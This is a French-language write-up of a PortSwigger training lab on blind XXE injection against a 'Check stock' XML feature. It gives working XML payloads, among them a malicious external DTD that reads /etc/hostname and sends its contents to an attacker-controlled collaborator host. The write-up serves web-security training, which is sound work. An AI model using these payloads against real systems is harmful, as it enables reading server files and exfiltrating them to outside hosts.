---
icon: file-code
---

# XXE aveugle - exfiltration via DTD externe

### Exploiting blind XXE to exfiltrate data using a malicious external DTD

{% embed url="https://portswigger.net/web-security/xxe/blind/lab-xxe-with-out-of-band-exfiltration" %}

Lab : fonctionnalité **"Check stock"** qui analyse du XML mais **n’affiche pas** le contenu injecté (blind XXE / OOB).\
Comportement observé : le parseur accepte une déclaration DOCTYPE reliant une DTD externe et effectue des requêtes vers celle-ci.

Exfiltrer silencieusement des données locales du serveur (par ex. `/etc/hostname`) en forçant le parseur XML à charger une DTD externe malveillante qui, elle-même, lit le fichier et déclenche une requête HTTP(S) vers notre serveur de contrôle (collaborator / exploit server) contenant le contenu lu.

#### Exemple de payload envoyé au serveur (appel initial qui inclut la DTD externe)

{% code overflow="wrap" %}
```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [<!ENTITY % myFile SYSTEM "https://2777wjy7kmh9uyirsd64t7zomfs6gw4l.oastify.com"> %myFile;]>
<stockCheck>
<productId>
2
</productId>
<storeId>
1
</storeId>
</stockCheck>
```
{% endcode %}

> Remarque : ici la DTD externe est hébergée sur notre serveur (exploit server). Le parseur doit la récupérer pour que l’attaque fonctionne.

<figure><img src="../../.gitbook/assets/{B7FE9B17-14B6-4F79-978E-4CBE814B2432}.png" alt=""><figcaption></figcaption></figure>

#### Contenu malveillant placé sur notre serveur (DTD externe)

La DTD fournie par le serveur d’exploit contient des entités qui lisent un fichier local et construisent une entité évaluée qui déclenchera une requête vers le collaborator avec le contenu exfiltré :

{% code overflow="wrap" %}
```xml
<!ENTITY % file SYSTEM "file:///etc/hostname">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'https://pibu769uv9sw5lte30hr4uabx23urkf9.oastify.com?content=%file;'>">
%eval;
%exfil;
```
{% endcode %}

Explication succincte :

* `%file` : lit le fichier local `file:///etc/hostname`.
* `%eval` : construit dynamiquement une nouvelle entité `exfil` dont la valeur est une URL ciblant notre serveur d’exfiltration et incluant le contenu de `%file` en paramètre `content`.
* `%eval;` et `%exfil;` provoquent l’expansion et la requête HTTP sortante contenant les données.

#### Exemple complet (appel final depuis l’attaquant vers l’application vulnérable)

{% code overflow="wrap" %}
```xml

<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [<!ENTITY % myFile SYSTEM "https://exploit-0a230088031451be8148386401b600f9.exploit-server.net/exploit"> %myFile;]>

<stockCheck>
<productId>
1
</productId>
<storeId>
1
</storeId>
</stockCheck>
```
{% endcode %}

* La DTD à `https://.../exploit` contient les définitions DTD malveillantes ci-dessus.
* Quand le parseur récupère et évalue cette DTD, il finit par effectuer une requête HTTP vers notre serveur d’exfiltration avec le contenu de `/etc/hostname`.

<figure><img src="../../.gitbook/assets/{291A914D-68D3-4308-9B31-13EDEA3D4821}.png" alt=""><figcaption></figcaption></figure>
